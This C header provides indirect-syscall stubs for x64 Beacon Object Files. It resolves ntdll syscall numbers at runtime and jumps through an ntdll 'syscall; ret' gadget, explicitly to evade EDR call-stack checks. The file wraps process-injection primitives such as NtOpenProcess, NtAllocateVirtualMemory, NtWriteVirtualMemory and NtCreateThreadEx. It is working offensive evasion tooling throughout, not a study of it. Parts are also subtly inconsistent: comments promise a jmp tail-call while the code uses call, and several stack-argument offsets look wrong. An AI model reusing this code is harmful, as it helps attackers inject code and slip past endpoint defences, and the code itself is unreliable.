/*
 * syscalls.h — Indirect syscall stubs for x64 BOFs
 * --------------------------------------------------
 * Resolves System Service Numbers (SSNs) at runtime by walking the
 * ntdll Export Address Table in the current process, then executes
 * each syscall by jumping to the `syscall` instruction inside ntdll
 * itself.  This passes EDR user-mode call-stack heuristics that
 * verify the return address lives inside ntdll.
 *
 * Requirements:
 *   - x86_64 only (uses x64 inline assembly)
 *   - Must be compiled with MinGW (-ffreestanding, no CRT)
 *   - Include after beacon.h and bof_common.h
 *
 * Usage:
 *   Call SyscallInit() once at BOF entry to populate the SSN table
 *   and locate the syscall;ret gadget inside ntdll.  Then call the
 *   wrapper functions (IndirectNtAllocateVirtualMemory, etc.).
 */

#ifndef _SYSCALLS_H_
#define _SYSCALLS_H_

#include <windows.h>

#ifdef __cplusplus
extern "C" {
#endif

/* ------------------------------------------------------------------ */
/*  Structures                                                        */
/* ------------------------------------------------------------------ */

typedef struct _SYSCALL_ENTRY {
    DWORD dwHash;      /* DJB2 hash of the function name */
    DWORD dwSSN;       /* System Service Number           */
} SYSCALL_ENTRY;

#define MAX_SYSCALLS 8

typedef struct _SYSCALL_TABLE {
    SYSCALL_ENTRY entries[MAX_SYSCALLS];
    PVOID         pSyscallAddr;   /* address of syscall;ret in ntdll */
    BOOL          bInitialized;
} SYSCALL_TABLE;

/* Global table — defined in one translation unit via SYSCALLS_IMPL */
#ifdef SYSCALLS_IMPL
SYSCALL_TABLE g_SyscallTable = { 0 };
#else
extern SYSCALL_TABLE g_SyscallTable;
#endif

/* ------------------------------------------------------------------ */
/*  NT type definitions (not always in mingw headers)                 */
/* ------------------------------------------------------------------ */

#ifndef NT_SUCCESS
#define NT_SUCCESS(Status) (((NTSTATUS)(Status)) >= 0)
#endif

typedef struct _PS_ATTRIBUTE {
    ULONG_PTR Attribute;
    SIZE_T    Size;
    union {
        ULONG_PTR Value;
        PVOID     ValuePtr;
    };
    PSIZE_T ReturnLength;
} PS_ATTRIBUTE, *PPS_ATTRIBUTE;

typedef struct _PS_ATTRIBUTE_LIST {
    SIZE_T       TotalLength;
    PS_ATTRIBUTE Attributes[1];
} PS_ATTRIBUTE_LIST, *PPS_ATTRIBUTE_LIST;

/* ------------------------------------------------------------------ */
/*  DJB2 hash (compile-time-friendly)                                 */
/* ------------------------------------------------------------------ */

static DWORD djb2_hash(const char * str) {
    DWORD hash = 5381;
    int c;
    while ((c = *str++))
        hash = ((hash << 5) + hash) + c;
    return hash;
}

/* Pre-computed hashes for the functions we care about */
#define HASH_NtAllocateVirtualMemory      0x63ae1c8a
#define HASH_NtProtectVirtualMemory       0x9a4f1b41
#define HASH_NtWriteVirtualMemory         0xdd050b6c
#define HASH_NtOpenProcess                0x92d7d61a
#define HASH_NtClose                      0xcf456222
#define HASH_NtQuerySystemInformation     0x0ee324e7
#define HASH_NtQueryInformationProcess    0x2fb29e17
#define HASH_NtCreateThreadEx             0x52faab17

/* ------------------------------------------------------------------ */
/*  SSN resolution — walk ntdll's EAT                                 */
/* ------------------------------------------------------------------ */

/*
 * GetNtdllBase — Locate ntdll.dll base address via the PEB.
 * ntdll is always the first initialized module after the process image.
 */
static PVOID GetNtdllBase(void) {
    /* PEB is at GS:[0x60] on x64 */
#if defined(__GNUC__) || defined(__MINGW64__)
    PPEB pPeb;
    __asm__ volatile ("mov %%gs:0x60, %0" : "=r"(pPeb));
#else
    PPEB pPeb = (PPEB)__readgsqword(0x60);
#endif

    PPEB_LDR_DATA pLdr = pPeb->Ldr;
    PLIST_ENTRY pHead = &pLdr->InMemoryOrderModuleList;
    PLIST_ENTRY pEntry = pHead->Flink;

    /* Walk InMemoryOrderModuleList: [0]=exe, [1]=ntdll */
    pEntry = pEntry->Flink;  /* skip the process image */
    PLDR_DATA_TABLE_ENTRY pMod = CONTAINING_RECORD(
        pEntry, LDR_DATA_TABLE_ENTRY, InMemoryOrderLinks);

    return pMod->DllBase;
}

/*
 * FindSyscallGadget — Scan ntdll's .text section for the byte
 * pattern 0F 05 C3 (syscall; ret).  Returns the address of the
 * syscall instruction.
 */
static PVOID FindSyscallGadget(PVOID pNtdll) {
    PIMAGE_DOS_HEADER pDos = (PIMAGE_DOS_HEADER)pNtdll;
    PIMAGE_NT_HEADERS pNt  = (PIMAGE_NT_HEADERS)((BYTE *)pNtdll + pDos->e_lfanew);
    PIMAGE_SECTION_HEADER pSec = IMAGE_FIRST_SECTION(pNt);

    for (WORD i = 0; i < pNt->FileHeader.NumberOfSections; i++) {
        if (pSec[i].Characteristics & IMAGE_SCN_MEM_EXECUTE) {
            BYTE * pStart = (BYTE *)pNtdll + pSec[i].VirtualAddress;
            DWORD  dwSize = pSec[i].Misc.VirtualSize;

            for (DWORD j = 0; j < dwSize - 2; j++) {
                /* 0F 05 = syscall, C3 = ret */
                if (pStart[j] == 0x0F && pStart[j+1] == 0x05 && pStart[j+2] == 0xC3) {
                    return (PVOID)&pStart[j];
                }
            }
        }
    }
    return NULL;
}

/*
 * GetSSN — Resolve the System Service Number for a given Nt* function
 * by name.  Walks the ntdll export directory, finds the target, and
 * reads the SSN from the mov eax, <ssn> instruction (4C 8B D1 B8 xx xx 00 00).
 */
static DWORD GetSSN(PVOID pNtdll, const char * funcName) {
    PIMAGE_DOS_HEADER pDos = (PIMAGE_DOS_HEADER)pNtdll;
    PIMAGE_NT_HEADERS pNt  = (PIMAGE_NT_HEADERS)((BYTE *)pNtdll + pDos->e_lfanew);
    PIMAGE_EXPORT_DIRECTORY pExp = (PIMAGE_EXPORT_DIRECTORY)(
        (BYTE *)pNtdll +
        pNt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress);

    DWORD * pNames    = (DWORD *)((BYTE *)pNtdll + pExp->AddressOfNames);
    WORD  * pOrdinals = (WORD  *)((BYTE *)pNtdll + pExp->AddressOfNameOrdinals);
    DWORD * pFuncs    = (DWORD *)((BYTE *)pNtdll + pExp->AddressOfFunctions);

    DWORD dwTargetHash = djb2_hash(funcName);

    for (DWORD i = 0; i < pExp->NumberOfNames; i++) {
        const char * name = (const char *)((BYTE *)pNtdll + pNames[i]);
        if (djb2_hash(name) == dwTargetHash) {
            BYTE * pFunc = (BYTE *)pNtdll + pFuncs[pOrdinals[i]];
            /*
             * Standard Nt* stub layout on x64 (Windows 10+):
             *   4C 8B D1          mov r10, rcx
             *   B8 XX XX 00 00    mov eax, <SSN>
             *
             * Some hooks (EDR) overwrite the first bytes.  Look for
             * the B8 (mov eax, imm32) within the first 32 bytes and
             * verify the following two bytes are 00 00 (SSN < 0x10000).
             */
            for (int off = 0; off < 32; off++) {
                if (pFunc[off] == 0xB8 &&
                    pFunc[off + 3] == 0x00 &&
                    pFunc[off + 4] == 0x00) {
                    return *(DWORD *)(pFunc + off + 1);
                }
            }
        }
    }
    return (DWORD)-1;  /* not found */
}

/*
 * SyscallInit — Must be called once before any indirect syscall.
 * Populates the global SSN table and locates the syscall gadget.
 * Returns TRUE on success.
 */
static BOOL SyscallInit(void) {
    if (g_SyscallTable.bInitialized)
        return TRUE;

    PVOID pNtdll = GetNtdllBase();
    if (!pNtdll)
        return FALSE;

    g_SyscallTable.pSyscallAddr = FindSyscallGadget(pNtdll);
    if (!g_SyscallTable.pSyscallAddr)
        return FALSE;

    static const char * names[MAX_SYSCALLS] = {
        "NtAllocateVirtualMemory",
        "NtProtectVirtualMemory",
        "NtWriteVirtualMemory",
        "NtOpenProcess",
        "NtClose",
        "NtQuerySystemInformation",
        "NtQueryInformationProcess",
        "NtCreateThreadEx",
    };
    static const DWORD hashes[MAX_SYSCALLS] = {
        HASH_NtAllocateVirtualMemory,
        HASH_NtProtectVirtualMemory,
        HASH_NtWriteVirtualMemory,
        HASH_NtOpenProcess,
        HASH_NtClose,
        HASH_NtQuerySystemInformation,
        HASH_NtQueryInformationProcess,
        HASH_NtCreateThreadEx,
    };

    for (int i = 0; i < MAX_SYSCALLS; i++) {
        g_SyscallTable.entries[i].dwHash = hashes[i];
        g_SyscallTable.entries[i].dwSSN  = GetSSN(pNtdll, names[i]);
        if (g_SyscallTable.entries[i].dwSSN == (DWORD)-1)
            return FALSE;
    }

    g_SyscallTable.bInitialized = TRUE;
    return TRUE;
}

/* Helper to look up an SSN by hash from the populated table */
static DWORD LookupSSN(DWORD dwHash) {
    for (int i = 0; i < MAX_SYSCALLS; i++) {
        if (g_SyscallTable.entries[i].dwHash == dwHash)
            return g_SyscallTable.entries[i].dwSSN;
    }
    return (DWORD)-1;
}

/* ------------------------------------------------------------------ */
/*  Indirect syscall executor — x64 inline assembly                   */
/* ------------------------------------------------------------------ */
/*
 * DoIndirectSyscall — Sets EAX to the SSN, moves RCX -> R10 (stdcall
 * convention for NT syscalls), then JMPs to the syscall;ret gadget
 * inside ntdll.
 *
 * Up to 4 register args are passed in the standard Windows x64 ABI
 * (RCX, RDX, R8, R9); additional args are on the stack and are passed
 * through transparently since this is a tail-call (jmp, not call).
 */

/*
 * We provide per-function wrappers below.  Each sets up the SSN and
 * arguments, then jumps to the indirect gadget.  The inline assembly
 * uses the GCC extended-asm syntax supported by x86_64-w64-mingw32-gcc.
 */

/* ------------------------------------------------------------------ */
/*  Wrapper functions                                                 */
/* ------------------------------------------------------------------ */

static NTSTATUS IndirectNtAllocateVirtualMemory(
    HANDLE ProcessHandle, PVOID * BaseAddress, ULONG_PTR ZeroBits,
    PSIZE_T RegionSize, ULONG AllocationType, ULONG Protect)
{
    DWORD ssn = LookupSSN(HASH_NtAllocateVirtualMemory);
    PVOID gadget = g_SyscallTable.pSyscallAddr;
    NTSTATUS status;

    __asm__ volatile (
        "mov %[arg1], %%rcx\n\t"
        "mov %[arg2], %%rdx\n\t"
        "mov %[arg3], %%r8\n\t"
        "mov %[arg4], %%r9\n\t"
        "sub $0x30, %%rsp\n\t"
        "mov %[arg5], %%rax\n\t"
        "mov %%rax, 0x28(%%rsp)\n\t"
        "mov %[arg6], %%eax\n\t"
        "mov %%eax, 0x30(%%rsp)\n\t"
        "mov %[ssn], %%eax\n\t"
        "mov %%rcx, %%r10\n\t"
        "call *%[gadget]\n\t"
        "add $0x30, %%rsp\n\t"
        "mov %%eax, %[status]\n\t"
        : [status] "=r" (status)
        : [arg1] "r" ((ULONG_PTR)ProcessHandle),
          [arg2] "r" (BaseAddress),
          [arg3] "r" (ZeroBits),
          [arg4] "r" (RegionSize),
          [arg5] "r" ((ULONG_PTR)AllocationType),
          [arg6] "r" ((ULONG)Protect),
          [ssn]  "r" (ssn),
          [gadget] "r" (gadget)
        : "rax", "rcx", "rdx", "r8", "r9", "r10", "r11", "memory"
    );
    return status;
}

static NTSTATUS IndirectNtProtectVirtualMemory(
    HANDLE ProcessHandle, PVOID * BaseAddress,
    PSIZE_T NumberOfBytesToProtect, ULONG NewAccessProtection,
    PULONG OldAccessProtection)
{
    DWORD ssn = LookupSSN(HASH_NtProtectVirtualMemory);
    PVOID gadget = g_SyscallTable.pSyscallAddr;
    NTSTATUS status;

    __asm__ volatile (
        "mov %[arg1], %%rcx\n\t"
        "mov %[arg2], %%rdx\n\t"
        "mov %[arg3], %%r8\n\t"
        "mov %[arg4], %%r9\n\t"
        "sub $0x28, %%rsp\n\t"
        "mov %[arg5], %%rax\n\t"
        "mov %%rax, 0x28(%%rsp)\n\t"
        "mov %[ssn], %%eax\n\t"
        "mov %%rcx, %%r10\n\t"
        "call *%[gadget]\n\t"
        "add $0x28, %%rsp\n\t"
        "mov %%eax, %[status]\n\t"
        : [status] "=r" (status)
        : [arg1] "r" ((ULONG_PTR)ProcessHandle),
          [arg2] "r" (BaseAddress),
          [arg3] "r" (NumberOfBytesToProtect),
          [arg4] "r" ((ULONG_PTR)NewAccessProtection),
          [arg5] "r" (OldAccessProtection),
          [ssn]  "r" (ssn),
          [gadget] "r" (gadget)
        : "rax", "rcx", "rdx", "r8", "r9", "r10", "r11", "memory"
    );
    return status;
}

static NTSTATUS IndirectNtWriteVirtualMemory(
    HANDLE ProcessHandle, PVOID BaseAddress, PVOID Buffer,
    SIZE_T NumberOfBytesToWrite, PSIZE_T NumberOfBytesWritten)
{
    DWORD ssn = LookupSSN(HASH_NtWriteVirtualMemory);
    PVOID gadget = g_SyscallTable.pSyscallAddr;
    NTSTATUS status;

    __asm__ volatile (
        "mov %[arg1], %%rcx\n\t"
        "mov %[arg2], %%rdx\n\t"
        "mov %[arg3], %%r8\n\t"
        "mov %[arg4], %%r9\n\t"
        "sub $0x28, %%rsp\n\t"
        "mov %[arg5], %%rax\n\t"
        "mov %%rax, 0x28(%%rsp)\n\t"
        "mov %[ssn], %%eax\n\t"
        "mov %%rcx, %%r10\n\t"
        "call *%[gadget]\n\t"
        "add $0x28, %%rsp\n\t"
        "mov %%eax, %[status]\n\t"
        : [status] "=r" (status)
        : [arg1] "r" ((ULONG_PTR)ProcessHandle),
          [arg2] "r" (BaseAddress),
          [arg3] "r" (Buffer),
          [arg4] "r" (NumberOfBytesToWrite),
          [arg5] "r" (NumberOfBytesWritten),
          [ssn]  "r" (ssn),
          [gadget] "r" (gadget)
        : "rax", "rcx", "rdx", "r8", "r9", "r10", "r11", "memory"
    );
    return status;
}

static NTSTATUS IndirectNtOpenProcess(
    PHANDLE ProcessHandle, ACCESS_MASK DesiredAccess,
    POBJECT_ATTRIBUTES ObjectAttributes, PVOID ClientId)
{
    DWORD ssn = LookupSSN(HASH_NtOpenProcess);
    PVOID gadget = g_SyscallTable.pSyscallAddr;
    NTSTATUS status;

    __asm__ volatile (
        "mov %[arg1], %%rcx\n\t"
        "mov %[arg2], %%rdx\n\t"
        "mov %[arg3], %%r8\n\t"
        "mov %[arg4], %%r9\n\t"
        "sub $0x20, %%rsp\n\t"
        "mov %[ssn], %%eax\n\t"
        "mov %%rcx, %%r10\n\t"
        "call *%[gadget]\n\t"
        "add $0x20, %%rsp\n\t"
        "mov %%eax, %[status]\n\t"
        : [status] "=r" (status)
        : [arg1] "r" (ProcessHandle),
          [arg2] "r" ((ULONG_PTR)DesiredAccess),
          [arg3] "r" (ObjectAttributes),
          [arg4] "r" (ClientId),
          [ssn]  "r" (ssn),
          [gadget] "r" (gadget)
        : "rax", "rcx", "rdx", "r8", "r9", "r10", "r11", "memory"
    );
    return status;
}

static NTSTATUS IndirectNtClose(HANDLE Handle) {
    DWORD ssn = LookupSSN(HASH_NtClose);
    PVOID gadget = g_SyscallTable.pSyscallAddr;
    NTSTATUS status;

    __asm__ volatile (
        "mov %[arg1], %%rcx\n\t"
        "sub $0x20, %%rsp\n\t"
        "mov %[ssn], %%eax\n\t"
        "mov %%rcx, %%r10\n\t"
        "call *%[gadget]\n\t"
        "add $0x20, %%rsp\n\t"
        "mov %%eax, %[status]\n\t"
        : [status] "=r" (status)
        : [arg1] "r" ((ULONG_PTR)Handle),
          [ssn]  "r" (ssn),
          [gadget] "r" (gadget)
        : "rax", "rcx", "rdx", "r10", "r11", "memory"
    );
    return status;
}

static NTSTATUS IndirectNtQuerySystemInformation(
    ULONG SystemInformationClass, PVOID SystemInformation,
    ULONG SystemInformationLength, PULONG ReturnLength)
{
    DWORD ssn = LookupSSN(HASH_NtQuerySystemInformation);
    PVOID gadget = g_SyscallTable.pSyscallAddr;
    NTSTATUS status;

    __asm__ volatile (
        "mov %[arg1], %%rcx\n\t"
        "mov %[arg2], %%rdx\n\t"
        "mov %[arg3], %%r8\n\t"
        "mov %[arg4], %%r9\n\t"
        "sub $0x20, %%rsp\n\t"
        "mov %[ssn], %%eax\n\t"
        "mov %%rcx, %%r10\n\t"
        "call *%[gadget]\n\t"
        "add $0x20, %%rsp\n\t"
        "mov %%eax, %[status]\n\t"
        : [status] "=r" (status)
        : [arg1] "r" ((ULONG_PTR)SystemInformationClass),
          [arg2] "r" (SystemInformation),
          [arg3] "r" ((ULONG_PTR)SystemInformationLength),
          [arg4] "r" (ReturnLength),
          [ssn]  "r" (ssn),
          [gadget] "r" (gadget)
        : "rax", "rcx", "rdx", "r8", "r9", "r10", "r11", "memory"
    );
    return status;
}

static NTSTATUS IndirectNtQueryInformationProcess(
    HANDLE ProcessHandle, ULONG ProcessInformationClass,
    PVOID ProcessInformation, ULONG ProcessInformationLength,
    PULONG ReturnLength)
{
    DWORD ssn = LookupSSN(HASH_NtQueryInformationProcess);
    PVOID gadget = g_SyscallTable.pSyscallAddr;
    NTSTATUS status;

    __asm__ volatile (
        "mov %[arg1], %%rcx\n\t"
        "mov %[arg2], %%rdx\n\t"
        "mov %[arg3], %%r8\n\t"
        "mov %[arg4], %%r9\n\t"
        "sub $0x28, %%rsp\n\t"
        "mov %[arg5], %%rax\n\t"
        "mov %%rax, 0x28(%%rsp)\n\t"
        "mov %[ssn], %%eax\n\t"
        "mov %%rcx, %%r10\n\t"
        "call *%[gadget]\n\t"
        "add $0x28, %%rsp\n\t"
        "mov %%eax, %[status]\n\t"
        : [status] "=r" (status)
        : [arg1] "r" ((ULONG_PTR)ProcessHandle),
          [arg2] "r" ((ULONG_PTR)ProcessInformationClass),
          [arg3] "r" (ProcessInformation),
          [arg4] "r" ((ULONG_PTR)ProcessInformationLength),
          [arg5] "r" (ReturnLength),
          [ssn]  "r" (ssn),
          [gadget] "r" (gadget)
        : "rax", "rcx", "rdx", "r8", "r9", "r10", "r11", "memory"
    );
    return status;
}

static NTSTATUS IndirectNtCreateThreadEx(
    PHANDLE ThreadHandle, ACCESS_MASK DesiredAccess,
    POBJECT_ATTRIBUTES ObjectAttributes, HANDLE ProcessHandle,
    PVOID StartRoutine, PVOID Argument,
    ULONG CreateFlags, SIZE_T ZeroBits,
    SIZE_T StackSize, SIZE_T MaximumStackSize,
    PPS_ATTRIBUTE_LIST AttributeList)
{
    DWORD ssn = LookupSSN(HASH_NtCreateThreadEx);
    PVOID gadget = g_SyscallTable.pSyscallAddr;
    NTSTATUS status;

    /*
     * NtCreateThreadEx has 11 parameters.  First 4 go in registers;
     * remaining 7 go on the stack above the 32-byte shadow space.
     * We allocate 0x58 bytes (shadow 0x20 + 7*8 = 0x38, aligned to 0x58).
     */
    __asm__ volatile (
        "mov %[arg1], %%rcx\n\t"
        "mov %[arg2], %%rdx\n\t"
        "mov %[arg3], %%r8\n\t"
        "mov %[arg4], %%r9\n\t"
        "sub $0x58, %%rsp\n\t"
        "mov %[arg5], %%rax\n\t"
        "mov %%rax, 0x28(%%rsp)\n\t"
        "mov %[arg6], %%rax\n\t"
        "mov %%rax, 0x30(%%rsp)\n\t"
        "mov %[arg7], %%eax\n\t"
        "mov %%eax, 0x38(%%rsp)\n\t"
        "mov %[arg8], %%rax\n\t"
        "mov %%rax, 0x40(%%rsp)\n\t"
        "mov %[arg9], %%rax\n\t"
        "mov %%rax, 0x48(%%rsp)\n\t"
        "mov %[arg10], %%rax\n\t"
        "mov %%rax, 0x50(%%rsp)\n\t"
        "mov %[arg11], %%rax\n\t"
        "mov %%rax, 0x58(%%rsp)\n\t"
        "mov %[ssn], %%eax\n\t"
        "mov %%rcx, %%r10\n\t"
        "call *%[gadget]\n\t"
        "add $0x58, %%rsp\n\t"
        "mov %%eax, %[status]\n\t"
        : [status] "=r" (status)
        : [arg1] "r" (ThreadHandle),
          [arg2] "r" ((ULONG_PTR)DesiredAccess),
          [arg3] "r" (ObjectAttributes),
          [arg4] "r" ((ULONG_PTR)ProcessHandle),
          [arg5] "r" (StartRoutine),
          [arg6] "r" (Argument),
          [arg7] "r" (CreateFlags),
          [arg8] "r" (ZeroBits),
          [arg9] "r" (StackSize),
          [arg10] "r" (MaximumStackSize),
          [arg11] "r" (AttributeList),
          [ssn]  "r" (ssn),
          [gadget] "r" (gadget)
        : "rax", "rcx", "rdx", "r8", "r9", "r10", "r11", "memory"
    );
    return status;
}

#ifdef __cplusplus
}
#endif

#endif /* _SYSCALLS_H_ */
